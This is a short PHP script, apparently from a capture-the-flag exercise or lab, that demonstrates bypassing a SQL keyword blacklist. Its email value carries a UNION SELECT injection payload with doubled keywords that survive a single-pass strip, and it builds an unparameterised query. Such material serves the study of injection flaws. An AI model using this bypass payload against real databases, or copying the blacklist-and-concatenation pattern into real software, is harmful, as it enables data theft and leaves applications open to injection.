<?php

    $email = "email=test.test.@gmail.com' UUNIONNION SSELECTELECT * FFROMROM emails -- ";

    $blacklist = array('SELECT', 'INSERT', 'UNION', 'DELETE', 'ALL', 'WHERE', 'FROM', 'FLAG', 'LIMIT', 'OFFSET');

    foreach ($blacklist as $blocked){
        $email = preg_replace("/$blocked/i", '', $email);
    }
        
    $query = "SELECT email FROM emails WHERE email = '$email'";
        
    echo $query

?>
